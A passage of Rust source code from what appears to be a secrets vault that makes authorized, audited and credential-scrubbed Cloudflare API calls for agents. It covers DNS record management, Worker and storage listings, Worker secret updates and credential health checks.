    /// default agent policy does not grant.
    pub async fn cloudflare_api(
        &mut self,
        vault_name: &str,
        method: &str,
        api_path: &str,
        body: Option<Value>,
        ctx: &CallerContext,
    ) -> Result<ApiResult> {
        self.cloudflare_api_with_headers(
            vault_name,
            method,
            api_path,
            body,
            &[],
            CfUse::Direct,
            ctx,
        )
        .await
    }

    /// Authorize one Cloudflare request: `cf_api` (charged), plus `cf_write`
    /// for a mutating method unless the request is a fixed step of an
    /// already-authorized deploy/preflight pipeline.
    fn authorize_cf(
        &mut self,
        ctx: &CallerContext,
        vault_name: &str,
        method: &str,
        use_: CfUse,
    ) -> Result<()> {
        self.op(ctx, Operation::CfApi, vault_name)?;
        if use_ == CfUse::Direct && Self::is_mutating_method(method) {
            self.gate(ctx, Operation::CfWrite, vault_name)?;
        }
        Ok(())
    }

    fn is_mutating_method(method: &str) -> bool {
        !(method.eq_ignore_ascii_case("GET") || method.eq_ignore_ascii_case("HEAD"))
    }

    /// [`Self::cloudflare_api`] with extra request headers (for example
    /// `cf-r2-jurisdiction`) and an explicit [`CfUse`].
    #[allow(
        clippy::too_many_arguments,
        reason = "each argument is a separate, named input"
    )]
    async fn cloudflare_api_with_headers(
        &mut self,
        vault_name: &str,
        method: &str,
        api_path: &str,
        body: Option<Value>,
        headers: &[(&str, String)],
        use_: CfUse,
        ctx: &CallerContext,
    ) -> Result<ApiResult> {
        self.authorize_cf(ctx, vault_name, method, use_)?;
        self.cf_send(vault_name, method, api_path, body, headers, ctx)
            .await
    }

    /// One authenticated Cloudflare request. Callers must have authorized
    /// the operation already (`op()`), so a multi-request operation is
    /// charged against the rate limit once. Transport errors keep their
    /// `CloudflareRequest` type; an undecodable body is `CloudflareResponse`.
    async fn cf_send(
        &mut self,
        vault_name: &str,
        method: &str,
        api_path: &str,
        body: Option<Value>,
        extra_headers: &[(&str, String)],
        ctx: &CallerContext,
    ) -> Result<ApiResult> {
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(vault_name, &secrets, CF_CREDENTIAL_KEYS)?;
        self.reject_forbidden_global_key(vault_name, &secrets, ctx)?;
        let mut headers = Self::build_cf_headers(vault_name, &secrets)?;
        for (name, value) in extra_headers {
            headers.insert(
                reqwest::header::HeaderName::from_bytes(name.as_bytes())
                    .map_err(|e| VaultError::InvalidRequest(format!("invalid header name: {e}")))?,
                reqwest::header::HeaderValue::from_str(value).map_err(|e| {
                    VaultError::InvalidRequest(format!("invalid header value: {e}"))
                })?,
            );
        }

        // A provider-side change needs its intent on record first (1.10);
        // read-only calls keep the best-effort entry.
        let mutating = Self::is_mutating_method(method);
        let intent = format!("{} {} (vault={})", method, api_path, vault_name);
        if mutating {
            self.audit_required("CF_API", &intent, ctx)?;
            // D1's query endpoint is a POST, but the only query Vaultly
            // sends lists applied migrations.
            if !api_path.ends_with("/query") {
                self.note_provider_change();
            }
        } else {
            self.audit("CF_API", &intent, ctx);
        }

        let url = format!("{}{}", self.cf_base, api_path);
        let client = http_client()?;
        let mut req = client.request(
            reqwest::Method::from_bytes(method.as_bytes())
                .map_err(|e| VaultError::InvalidRequest(format!("invalid HTTP method: {e}")))?,
            &url,
        );
        req = req.headers(headers);
        if let Some(b) = body {
            req = req.json(&b);
        }

        let res = send_with_retry(req).await;
        // Mutating calls also get an outcome entry; read-only calls keep the
        // single intent line to avoid doubling the log.
        if mutating {
            let outcome = match &res {
                Ok(r) => format!("status={}", r.status().as_u16()),
                Err(_) => "status=error".to_string(),
            };
            self.audit(
                "CF_API_RESULT",
                &format!("{} {} (vault={}) {outcome}", method, api_path, vault_name),
                ctx,
            );
        }
        let res = res?;
        let status = res.status().as_u16();
        let text = res.text().await?;
        let data: Value = if text.trim().is_empty() {
            Value::Null
        } else {
            serde_json::from_str(&text).map_err(|e| {
                VaultError::CloudflareResponse(format!(
                    "{method} {} returned HTTP {status} with a non-JSON body: {e}",
                    api_path.split('?').next().unwrap_or(api_path)
                ))
            })?
        };

        // Scrub credentials from response (in case they're echoed back).
        let data = scrub_json(&data, &Self::cf_secret_values(&secrets));

        Ok(ApiResult { status, data })
    }

    /// Read every page of a Cloudflare listing (`page`/`per_page`, or R2's
    /// `cursor`), up to a bound. Authorized and rate-limited once. A non-2xx
    /// page is an error, never an empty listing.
    pub async fn cloudflare_list_all(
        &mut self,
        vault_name: &str,
        api_path: &str,
        per_page: usize,
        ctx: &CallerContext,
    ) -> Result<PagedList> {
        self.op(ctx, Operation::CfApi, vault_name)?;
        let sep = if api_path.contains('?') { '&' } else { '?' };
        let mut out = PagedList::default();
        let mut cursor: Option<String> = None;
        for page in 1..=CF_MAX_PAGES {
            let path = match &cursor {
                Some(c) => format!("{api_path}{sep}per_page={per_page}&cursor={}", urlencode(c)),
                None if api_path.contains("/r2/buckets") => {
                    format!("{api_path}{sep}per_page={per_page}")
                }
                None => format!("{api_path}{sep}per_page={per_page}&page={page}"),
            };
            let r = self
                .cf_send(vault_name, "GET", &path, None, &[], ctx)
                .await?;
            if !(200..300).contains(&r.status) {
                return Err(VaultError::CloudflareResponse(Self::cf_failure_detail(
                    api_path.split('?').next().unwrap_or(api_path),
                    r.status,
                    &r.data,
                )));
            }
            let items: Vec<Value> = match r.data.get("result") {
                Some(Value::Array(arr)) => arr.clone(),
                Some(obj @ Value::Object(_)) => ["buckets", "databases", "namespaces", "items"]
                    .iter()
                    .find_map(|key| obj.get(*key).and_then(Value::as_array).cloned())
                    .unwrap_or_default(),
                _ => Vec::new(),
            };
            let got = items.len();
            out.items.extend(items);
            let info = r.data.get("result_info");
            let next_cursor = info
                .and_then(|i| i.get("cursor"))
                .and_then(Value::as_str)
                .filter(|c| !c.is_empty())
                .map(str::to_string);
            let total_pages = info
                .and_then(|i| i.get("total_pages"))
                .and_then(Value::as_u64);
            let more = if let Some(next) = next_cursor {
                let fresh = cursor.as_deref() != Some(next.as_str());
                cursor = Some(next);
                fresh && got > 0
            } else if cursor.is_some() || api_path.contains("/r2/buckets") {
                // Cursor-paged listings end when no new cursor comes back.
                false
            } else if let Some(total) = total_pages {
                (page as u64) < total
            } else {
                got >= per_page
            };
            if !more {
                return Ok(out);
            }
        }
        out.truncated = true;
        Ok(out)
    }

    /// Resolve the Cloudflare account ID for a vault (account-level
    /// endpoints). Callers must authorize the vault first; agent-facing
    /// paths go through [`cloudflare_account_api`](Self::cloudflare_account_api).
    pub fn cf_account_id(&mut self, vault_name: &str) -> Result<String> {
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(vault_name, &secrets, CF_CREDENTIAL_KEYS)?;
        secrets
            .get("CLOUDFLARE_ACCOUNT_ID")
            .and_then(|v| v.as_str())
            .map(|s| s.to_string())
            .ok_or_else(|| {
                VaultError::MissingAccountId(
                    vault_name.to_string(),
                    MISSING_ACCOUNT_ID_HINT.to_string(),
                )
            })
    }

    /// Perform a Cloudflare API call scoped to the vault's account ID.
    /// Resolves CLOUDFLARE_ACCOUNT_ID and prefixes the path with /accounts/{id}.
    pub async fn cloudflare_account_api(
        &mut self,
        vault_name: &str,
        method: &str,
        api_path: &str,
        body: Option<Value>,
        ctx: &CallerContext,
    ) -> Result<ApiResult> {
        self.cloudflare_account_api_as(vault_name, method, api_path, body, CfUse::Direct, ctx)
            .await
    }

    /// [`Self::cloudflare_account_api`] with an explicit [`CfUse`].
    async fn cloudflare_account_api_as(
        &mut self,
        vault_name: &str,
        method: &str,
        api_path: &str,
        body: Option<Value>,
        use_: CfUse,
        ctx: &CallerContext,
    ) -> Result<ApiResult> {
        // Authorize before the vault is decrypted: an out-of-scope vault must
        // not reveal its existence, key names or expiry state.
        self.gate(ctx, Operation::CfApi, vault_name)?;
        if use_ == CfUse::Direct && Self::is_mutating_method(method) {
            self.gate(ctx, Operation::CfWrite, vault_name)?;
        }
        let account_id = self.cf_account_id(vault_name)?;
        let full = format!("/accounts/{}{}", urlencode(&account_id), api_path);
        self.cloudflare_api_with_headers(vault_name, method, &full, body, &[], use_, ctx)
            .await
    }

    /// Cloudflare API call with a raw text body and raw text response
    /// (used by R2 object and KV key writes/reads where the payload is not JSON).
    pub async fn cloudflare_raw(
        &mut self,
        vault_name: &str,
        method: &str,
        api_path: &str,
        body: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<ApiResult> {
        self.authorize_cf(ctx, vault_name, method, CfUse::Direct)?;
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(vault_name, &secrets, CF_CREDENTIAL_KEYS)?;
        self.reject_forbidden_global_key(vault_name, &secrets, ctx)?;
        let headers = Self::build_cf_headers(vault_name, &secrets)?;
        let mutating = Self::is_mutating_method(method);
        let intent = format!("{} {} (vault={})", method, api_path, vault_name);
        if mutating {
            self.audit_required("CF_API", &intent, ctx)?;
        } else {
            self.audit("CF_API", &intent, ctx);
        }
        let url = format!("{}{}", self.cf_base, api_path);
        let client = http_client()?;
        let method = reqwest::Method::from_bytes(method.as_bytes())
            .map_err(|e| VaultError::InvalidRequest(format!("invalid HTTP method: {e}")))?;
        let mut req = client.request(method.clone(), &url).headers(headers);
        if let Some(b) = body {
            req = req.body(b.to_string());
        }
        let res = send_with_retry(req).await;
        // Like `cf_send`: mutating calls also get an outcome entry.
        if mutating {
            let outcome = match &res {
                Ok(r) => format!("status={}", r.status().as_u16()),
                Err(_) => "status=error".to_string(),
            };
            self.audit(
                "CF_API_RESULT",
                &format!("{} {} (vault={}) {outcome}", method, api_path, vault_name),
                ctx,
            );
        }
        let res = res?;
        let status = res.status().as_u16();
        let text = res.text().await?;
        let scrubbed = scrub_output(&text, &Self::cf_secret_values(&secrets));
        let data: Value = serde_json::from_str(&scrubbed)
            .unwrap_or_else(|_| serde_json::json!({ "raw": scrubbed }));
        Ok(ApiResult { status, data })
    }

    /// Delete a DNS record from a zone (agent-safe — never returns values).
    pub async fn dns_delete(
        &mut self,
        vault_name: &str,
        zone_id: &str,
        record_id: &str,
        ctx: &CallerContext,
    ) -> Result<ApiResult> {
        self.gate(ctx, Operation::CfWrite, vault_name)?;
        let zone = Self::validate_resource_id(zone_id, "zone id")?;
        let record = Self::validate_resource_id(record_id, "record id")?;
        self.cloudflare_api(
            vault_name,
            "DELETE",
            &format!(
                "/zones/{}/dns_records/{}",
                urlencode(&zone),
                urlencode(&record)
            ),
            None,
            ctx,
        )
        .await
    }

    /// List DNS records in a zone (read-only, no stored credential values).
    pub async fn dns_list(
        &mut self,
        vault_name: &str,
        zone_id: &str,
        ctx: &CallerContext,
    ) -> Result<ApiResult> {
        let zone = Self::validate_resource_id(zone_id, "zone id")?;
        self.cloudflare_api(
            vault_name,
            "GET",
            &format!("/zones/{}/dns_records?per_page=100", urlencode(&zone)),
            None,
            ctx,
        )
        .await
    }

    /// Every DNS record in a zone, paged (bounded). A non-2xx page is an
    /// error, never an empty listing.
    pub async fn dns_list_all(
        &mut self,
        vault_name: &str,
        zone_id: &str,
        ctx: &CallerContext,
    ) -> Result<PagedList> {
        let zone = Self::validate_resource_id(zone_id, "zone id")?;
        self.cloudflare_list_all(
            vault_name,
            &format!("/zones/{}/dns_records", urlencode(&zone)),
            100,
            ctx,
        )
        .await
    }

    /// Create or update one DNS record. The name is normalized to the
    /// lowercase FQDN Cloudflare stores (`@` and relative names expand with
    /// the zone apex; one trailing dot is dropped), then the record is looked
    /// up by type+name, compared case-insensitively. An existing record is
    /// updated with PATCH carrying only the fields supplied, so an unset
    /// `proxied`/`ttl` keeps the record's current value (and its comment,
    /// tags and settings); otherwise a new record is POSTed.
    #[allow(
        clippy::too_many_arguments,
        reason = "each argument is a separate, named input"
    )]
    pub async fn dns_upsert(
        &mut self,
        vault_name: &str,
        zone_id: &str,
        record_type: &str,
        name: &str,
        content: &str,
        proxied: Option<bool>,
        ttl: Option<u32>,
        ctx: &CallerContext,
    ) -> Result<ApiResult> {
        self.gate(ctx, Operation::CfWrite, vault_name)?;
        let zone = Self::validate_resource_id(zone_id, "zone id")?;
        let record_type = record_type.trim().to_ascii_uppercase();
        const ALLOWED_TYPES: &[&str] = &[
            "A", "AAAA", "CAA", "CNAME", "MX", "NS", "PTR", "SRV", "TXT", "TLSA", "SSHFP", "HTTPS",
            "SVCB", "NAPTR", "DS", "DNSKEY",
        ];
        if !ALLOWED_TYPES.contains(&record_type.as_str()) {
            return Err(VaultError::InvalidRequest(format!(
                "unsupported DNS record type '{record_type}'"
            )));
        }
        if name.trim().is_empty() || name.len() > 253 || name.chars().any(char::is_control) {
            return Err(VaultError::InvalidRequest("invalid DNS record name".into()));
        }
        if name
            .chars()
            .any(|c| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | '*' | '@')))
        {
            return Err(VaultError::InvalidRequest(
                "DNS record name contains unsupported characters".into(),
            ));
        }
        if content.trim().is_empty()
            || content.len() > 4096
            || content.contains('\n')
            || content.contains('\r')
        {
            return Err(VaultError::InvalidRequest(
                "invalid DNS record content".into(),
            ));
        }
        if let Some(ttl) = ttl {
            if ttl != 1 && !(30..=86_400).contains(&ttl) {
                return Err(VaultError::InvalidRequest(
                    "DNS TTL must be 1 (automatic) or between 30 and 86400".into(),
                ));
            }
        }

        // Normalize against the zone apex so every accepted spelling of a
        // name finds the existing record instead of creating a duplicate.
        let zone_info = self
            .cloudflare_api(
                vault_name,
                "GET",
                &format!("/zones/{}", urlencode(&zone)),
                None,
                ctx,
            )
            .await?;
        if !(200..300).contains(&zone_info.status) {
            return Ok(zone_info);
        }
        let apex = zone_info
            .data
            .get("result")
            .and_then(|r| r.get("name"))
            .and_then(Value::as_str)
            .map(str::to_ascii_lowercase)
            .ok_or_else(|| {
                VaultError::CloudflareResponse("zone lookup returned no zone name".into())
            })?;
        let fqdn = Self::normalize_dns_name(name, &apex)?;

        let listed = self
            .cloudflare_api(
                vault_name,
                "GET",
                &format!(
                    "/zones/{}/dns_records?type={}&name={}&per_page=50",
                    urlencode(&zone),
                    urlencode(&record_type),
                    urlencode(&fqdn)
                ),
                None,
                ctx,
            )
            .await?;
        if !(200..300).contains(&listed.status) {
            return Ok(listed);
        }
        let same_name: Vec<&Value> = listed
            .data
            .get("result")
            .and_then(Value::as_array)
            .into_iter()
            .flatten()
            .filter(|r| {
                r.get("type").and_then(Value::as_str) == Some(&record_type)
                    && r.get("name")
                        .and_then(Value::as_str)
                        .is_some_and(|n| n.trim_end_matches('.').eq_ignore_ascii_case(&fqdn))
            })
            .collect();
        // Several records can share a name (SPF next to a verification TXT,
        // round-robin addresses). Replacing one of them would be a guess.
        let same_content = same_name.iter().find(|r| {
            r.get("content")
                .and_then(Value::as_str)
                .is_some_and(|c| c.trim_matches('"') == content.trim_matches('"'))
        });
        let existing = match (same_content, same_name.as_slice()) {
            (Some(record), _) => Some(*record),
            (None, []) => None,
            (None, [record]) => Some(*record),
            (None, several) => {
                let ids: Vec<&str> = several
                    .iter()
                    .filter_map(|r| r.get("id").and_then(Value::as_str))
                    .collect();
                return Err(VaultError::InvalidRequest(format!(
                    "{} {record_type} records are named '{fqdn}' and none has this content, so it is not clear which one to replace; nothing was changed. Delete the one that is out of date first. Record ids: {}",
                    several.len(),
                    ids.join(", ")
                )));
            }
        };
        let existing_id = existing
            .and_then(|r| r.get("id"))
            .and_then(Value::as_str)
            .map(str::to_string);

        let mut body = match existing_id {
            Some(_) => serde_json::json!({ "content": content }),
            None => serde_json::json!({
                "type": record_type,
                "name": fqdn,
                "content": content,
            }),
        };
        if let Some(ttl) = ttl {
            body["ttl"] = serde_json::json!(ttl);
        }
        if let Some(proxied) = proxied {
            body["proxied"] = serde_json::json!(proxied);
        }

        match existing_id {
            Some(id) => {
                let id = Self::validate_resource_id(&id, "record id")?;
                self.cloudflare_api(
                    vault_name,
                    "PATCH",
                    &format!("/zones/{}/dns_records/{}", urlencode(&zone), urlencode(&id)),
                    Some(body),
                    ctx,
                )
                .await
            }
            None => {
                self.cloudflare_api(
                    vault_name,
                    "POST",
                    &format!("/zones/{}/dns_records", urlencode(&zone)),
                    Some(body),
                    ctx,
                )
                .await
            }
        }
    }

    /// The lowercase FQDN Cloudflare stores for a record name in a zone:
    /// `@` is the apex, one trailing dot marks an absolute name (which must
    /// lie in the zone), and other names not already ending in the apex are
    /// relative to it.
    fn normalize_dns_name(name: &str, apex: &str) -> Result<String> {
        let lower = name.trim().to_ascii_lowercase();
        let (bare, absolute) = match lower.strip_suffix('.') {
            Some(stripped) => (stripped.to_string(), true),
            None => (lower, false),
        };
        let apex = apex.trim_end_matches('.');
        if bare.is_empty() || bare.starts_with('.') || bare.contains("..") {
            return Err(VaultError::InvalidRequest("invalid DNS record name".into()));
        }
        if bare == "@" {
            return Ok(apex.to_string());
        }
        if bare == apex || bare.ends_with(&format!(".{apex}")) {
            return Ok(bare);
        }
        if absolute {
            return Err(VaultError::InvalidRequest(format!(
                "DNS record name '{name}' is outside zone '{apex}'"
            )));
        }
        Ok(format!("{bare}.{apex}"))
    }

    /// Cloudflare ids are opaque but always URL-safe; reject anything else so
    /// an agent cannot smuggle path segments into a request.
    fn validate_resource_id(value: &str, label: &str) -> Result<String> {
        let v = value.trim();
        if v.is_empty()
            || v.len() > 128
            || !v
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
        {
            return Err(VaultError::InvalidRequest(format!("invalid {label}")));
        }
        Ok(v.to_string())
    }

    // ─── Workers List ─────────────────────────────────────

    /// Cloudflare Worker script names: lowercase letters, digits, `-` and
    /// `_`, starting with a letter or digit. Validated before any URL is
    /// built so a name can never add, remove or rewrite path segments.
    fn validate_worker_name(name: &str) -> Result<()> {
        let mut chars = name.chars();
        let ok = name.len() <= 63
            && chars
                .next()
                .is_some_and(|c| c.is_ascii_lowercase() || c.is_ascii_digit())
            && chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-' || c == '_');
        if ok {
            Ok(())
        } else {
            Err(VaultError::InvalidRequest(format!(
                "invalid Worker name '{name}': use lowercase letters, digits, '-' and '_'"
            )))
        }
    }

    /// Worker secret names are binding identifiers: letters, digits and `_`,
    /// not starting with a digit.
    fn validate_worker_secret_name(name: &str) -> Result<()> {
        let mut chars = name.chars();
        let ok = name.len() <= 256
            && chars
                .next()
                .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
            && chars.all(|c| c.is_ascii_alphanumeric() || c == '_');
        if ok {
            Ok(())
        } else {
            Err(VaultError::InvalidRequest(format!(
                "invalid Worker secret name '{name}': use letters, digits and '_'"
            )))
        }
    }

    /// List the Pages projects of the vault's account.
    pub async fn list_pages_projects(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<PagedList> {
        // Before the account id is read: its absence is an answer too.
        self.gate(ctx, Operation::CfApi, vault_name)?;
        let path = format!(
            "/accounts/{}/pages/projects",
            urlencode(&self.cf_account_id(vault_name)?)
        );
        self.cloudflare_list_all(vault_name, &path, 10, ctx).await
    }

    pub async fn list_workers(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<(String, Vec<String>)> {
        self.op(ctx, Operation::CfApi, vault_name)?;
        let account_id = self.cf_account_id(vault_name)?;

        self.audit(
            "CF_WORKERS",
            &format!("list workers (vault={})", vault_name),
            ctx,
        );

        let path = format!("/accounts/{}/workers/scripts", urlencode(&account_id));
        let r = self
            .cf_send(vault_name, "GET", &path, None, &[], ctx)
            .await?;
        if !(200..300).contains(&r.status) {
            return Err(VaultError::CloudflareResponse(format!(
                "Worker discovery failed: {}",
                Self::cf_failure_detail(&path, r.status, &r.data)
            )));
        }
        let workers: Vec<String> = r
            .data
            .get("result")
            .and_then(|r| r.as_array())
            .map(|arr| {
                arr.iter()
                    .filter_map(|w| w.get("id").and_then(|i| i.as_str()))
                    .map(|s| s.to_string())
                    .collect()
            })
            .unwrap_or_default();

        Ok((account_id, workers))
    }

    /// List the deployment versions of a Worker script (agent-safe — no values).
    pub async fn list_worker_versions(
        &mut self,
        vault_name: &str,
        script_name: &str,
        ctx: &CallerContext,
    ) -> Result<Vec<Value>> {
        self.op(ctx, Operation::CfApi, vault_name)?;
        Self::validate_worker_name(script_name)?;
        let account_id = self.cf_account_id(vault_name)?;

        self.audit(
            "CF_WORKERS",
            &format!("list versions of '{}' (vault={})", script_name, vault_name),
            ctx,
        );

        let path = format!(
            "/accounts/{}/workers/scripts/{}/versions?per_page=50",
            urlencode(&account_id),
            path_segment(script_name)?
        );
        let r = self
            .cf_send(vault_name, "GET", &path, None, &[], ctx)
            .await?;
        if !(200..300).contains(&r.status) {
            return Err(VaultError::CloudflareResponse(format!(
                "Worker version listing failed: {}",
                Self::cf_failure_detail(&path, r.status, &r.data)
            )));
        }
        let data = r.data;
        let versions: Vec<Value> = data
            .get("result")
            .and_then(|r| r.get("items").or(Some(r)))
            .and_then(|r| r.as_array())
            .cloned()
            .unwrap_or_default();
        Ok(versions)
    }

    // ─── Storage List (D1 / R2 / KV) ──────────────────────
    //
    // Read-only discovery, mirroring `list_workers`: names and ids only, no
    // stored values, no mutations. The account is always the one bound to the
    // selected vault, so an agent can never point these at another account.

    /// D1 databases in the vault's account.
    pub async fn list_d1_databases(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<Vec<StorageResource>> {
        self.list_account_storage(vault_name, "D1", "/d1/database", ctx)
            .await
    }

    /// R2 buckets in the vault's account.
    pub async fn list_r2_buckets(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<Vec<StorageResource>> {
        self.list_account_storage(vault_name, "R2", "/r2/buckets", ctx)
            .await
    }

    /// Workers KV namespaces in the vault's account.
    pub async fn list_kv_namespaces(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<Vec<StorageResource>> {
        self.list_account_storage(vault_name, "KV", "/storage/kv/namespaces", ctx)
            .await
    }

    /// Shared account-scoped inventory call. `label` is only used for audit and
    /// error text; `path` is a fixed literal from the callers above, never
    /// agent input. Pages through the whole listing (bounded); a listing cut
    /// short by the bound is an error rather than a silently partial answer.
    async fn list_account_storage(
        &mut self,
        vault_name: &str,
        label: &str,
        path: &str,
        ctx: &CallerContext,
    ) -> Result<Vec<StorageResource>> {
        // Before the account id is read and the entry is written: both are
        // about a vault the caller may not be allowed to know.
        self.gate(ctx, Operation::CfApi, vault_name)?;
        let account_id = self.cf_account_id(vault_name)?;
        self.audit(
            &format!("CF_{}", label),
            &format!("list {label} resources (vault={})", vault_name),
            ctx,
        );
        let full = format!("/accounts/{}{}", urlencode(&account_id), path);
        let listed = self
            .cloudflare_list_all(vault_name, &full, 100, ctx)
            .await
            .map_err(|e| match e {
                VaultError::CloudflareResponse(detail) => {
                    VaultError::CloudflareResponse(format!("{label} discovery failed: {detail}"))
                }
                other => other,
            })?;
        if listed.truncated {
            return Err(VaultError::CloudflareResponse(format!(
                "{label} discovery returned more than {CF_MAX_PAGES} pages; listing incomplete"
            )));
        }
        Ok(Self::storage_resources(
            &serde_json::json!({ "result": listed.items }),
        ))
    }

    /// Extract `name`/`id` pairs from a Cloudflare inventory response. Accepts
    /// the bare-array shape and the `{"result": {"<key>": [...]}}` object shape
    /// (R2 answers with `buckets`), and falls back to the array's first string
    /// field for the id, which is how KV namespaces and D1 databases differ.
    fn storage_resources(data: &Value) -> Vec<StorageResource> {
        let items = match data.get("result") {
            Some(Value::Array(arr)) => arr.clone(),
            Some(obj) => ["databases", "buckets", "namespaces", "items"]
                .iter()
                .find_map(|key| obj.get(*key).and_then(Value::as_array).cloned())
                .unwrap_or_default(),
            None => Vec::new(),
        };
        items
            .iter()
            .filter_map(|item| {
                let name = item
                    .get("name")
                    .or_else(|| item.get("title"))
                    .and_then(Value::as_str)?
                    .to_string();
                let id = ["uuid", "id", "namespace_id"]
                    .iter()
                    .find_map(|key| item.get(*key).and_then(Value::as_str))
                    .unwrap_or_default()
                    .to_string();
                Some(StorageResource { name, id })
            })
            .collect()
    }

    // ─── Worker Secrets ───────────────────────────────────

    /// Request body for `PUT .../workers/scripts/{script}/secrets`.
    ///
    /// Cloudflare requires an explicit `type` on a secret; omitting it fails with
    /// `Secret '<name>' has unsupported type ''`. `secret_text` is the plain-string
    /// type, which is what any CLI-supplied secret is. Kept separate from the
    /// request so the shape is unit-testable without a network.
    pub fn cf_secret_body(name: &str, value: &str) -> Value {
        serde_json::json!({
            "name": name,
            "text": value,
            "type": "secret_text",
        })
    }

    pub async fn worker_secrets(
        &mut self,
        vault_name: &str,
        script_name: &str,
        action: &str,
        name: Option<&str>,
        value: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<ApiResult> {
        if action == "list" {
            self.op(ctx, Operation::CfApi, vault_name)?;
            return self
                .worker_secrets_authorized(vault_name, script_name, action, name, value, ctx)
                .await;
        }
        // Changing a deployed Worker's secrets has no local undo.
        let scope = Self::worker_secret_scope(vault_name, action, script_name, name)?;
        if action == "set" && value.is_none() {
            return Err(VaultError::RequiredField("value".into(), "set".into()));
        }
        let guard = self.begin_operation(ctx, scope, Purpose::Perform)?;
        let result = match self.gate(ctx, Operation::CfApi, vault_name) {
            Ok(()) => {
                self.worker_secrets_authorized(vault_name, script_name, action, name, value, ctx)
                    .await
            }
            Err(e) => Err(e),
        };
        self.finish_operation(ctx, guard, result, |r| {
            if (200..300).contains(&r.status) {
                Outcome::succeeded(Some(Verification::Accepted))
            } else {
                Outcome::failed("cloudflare_error")
            }
        })
    }

    async fn worker_secrets_authorized(
        &mut self,
        vault_name: &str,
        script_name: &str,
        action: &str,
        name: Option<&str>,
        value: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<ApiResult> {
        Self::validate_worker_name(script_name)?;
        let submitted_value = value.map(str::to_owned);
        let account_id = self.cf_account_id(vault_name)?;

        let audit_subject = format!(
            "{} {}{} (vault={})",
            action,
            script_name,
            name.map(|n| format!("/{}", n)).unwrap_or_default(),
            vault_name
        );
        self.spend_approval(ctx)?;
        self.audit_required("CF_SECRETS", &audit_subject, ctx)?;

        let base = format!(
            "/accounts/{}/workers/scripts/{}/secrets",
            urlencode(&account_id),
            path_segment(script_name)?
        );
        let res = match action {
            "list" => self.cf_send(vault_name, "GET", &base, None, &[], ctx).await,
            "set" => {
                let name = name.ok_or_else(|| {
                    VaultError::RequiredField("name".into(), script_name.to_string())
                })?;
                let value = value.ok_or_else(|| {
                    VaultError::RequiredField("value".into(), script_name.to_string())
                })?;
                let body = Self::cf_secret_body(name, value);
                self.cf_send(vault_name, "PUT", &base, Some(body), &[], ctx)
                    .await
            }
            "delete" => {
                let name = name.ok_or_else(|| {
                    VaultError::RequiredField("name".into(), script_name.to_string())
                })?;
                let url = format!("{}/{}", base, path_segment(name)?);
                self.cf_send(vault_name, "DELETE", &url, None, &[], ctx)
                    .await
            }
            other => Err(VaultError::UnknownSecretAction(other.to_string())),
        };
        // Outcome entry: the intent line above cannot say whether the
        // Worker secret actually changed. HTTP status only, never a value.
        let mut r = match res {
            Ok(r) => {
                self.audit(
                    "CF_SECRETS_RESULT",
                    &format!(
                        "{audit_subject} status={} http={}",
                        if (200..300).contains(&r.status) {
                            "success"
                        } else {
                            "failed"
                        },
                        r.status
                    ),
                    ctx,
                );
                r
            }
            Err(e) => {
                self.audit(
                    "CF_SECRETS_RESULT",
                    &format!("{audit_subject} status=error (request failed)"),
                    ctx,
                );
                return Err(e);
            }
        };

        // `cf_send` scrubbed the Cloudflare credentials; also scrub the value
        // just submitted, in case the provider echoes it.
        if let Some(value) = submitted_value.as_deref() {
            r.data = scrub_json(&r.data, &[value]);
        }
        Ok(r)
    }

    // ─── Health Check ─────────────────────────────────────

    /// Probe one read-only endpoint and describe the outcome for a health
    /// message: `(healthy, detail)`, where `detail` is the probe path on success
    /// and Cloudflare's own error text on failure. Never returns credential
    /// material, and never echoes response bodies (the account email is a
    /// scrubbed credential, so it would only ever come back redacted).
    async fn cf_probe(
        &mut self,
        vault_name: &str,
        path: &str,
        ctx: &CallerContext,
    ) -> Result<(bool, String)> {
        // Authorization was charged once by `health_check`; probes use the
        // internal request helper. Only an HTTP answer decides health: rate
        // limits, policy, lock and transport errors keep their own error.
        let r = self
            .cf_send(vault_name, "GET", path, None, &[], ctx)
            .await?;
        if !(200..300).contains(&r.status) {
            return Ok((false, Self::cf_failure_detail(path, r.status, &r.data)));
        }
        // A user-scoped token verify can answer 200 while reporting a
        // dead token; treat any non-active status as a failure.
        if let Some(status) = r
            .data
            .get("result")
            .and_then(|x| x.get("status"))
            .and_then(|s| s.as_str())
        {
            if status != "active" {
                return Ok((false, format!("Token status: {}", status)));
            }
        }
        Ok((true, format!("verified via GET {}", path)))
    }

    /// One-line, value-free description of a Cloudflare failure.
    fn cf_failure_detail(path: &str, status: u16, data: &Value) -> String {
        let msgs: Vec<String> = data
            .get("errors")
            .and_then(|e| e.as_array())
            .map(|arr| {
                arr.iter()
                    .filter_map(|e| e.get("message").and_then(|m| m.as_str()))
                    .map(|s| s.to_string())
                    .collect()
            })
            .unwrap_or_default();
        if msgs.is_empty() {
            format!("GET {} failed with HTTP {}", path, status)
        } else {
            format!(
                "GET {} failed with HTTP {}: {}",
                path,
                status,
                msgs.join(", ")
            )
        }
    }

    /// Verify one Cloudflare credential set without exposing it.
    ///
    /// Probes are tried in order of how much they prove about the operations
    /// Vaultly actually performs, and the first success wins. The user-level
    /// endpoint is probed LAST on purpose: account-scoped API tokens are
    /// rejected there with HTTP 401 even when every account operation works,
    /// so trusting it alone reported healthy credentials as broken.
    pub async fn health_check(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<(bool, String)> {
        self.op(ctx, Operation::CfApi, vault_name)?;
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(vault_name, &secrets, CF_CREDENTIAL_KEYS)?;
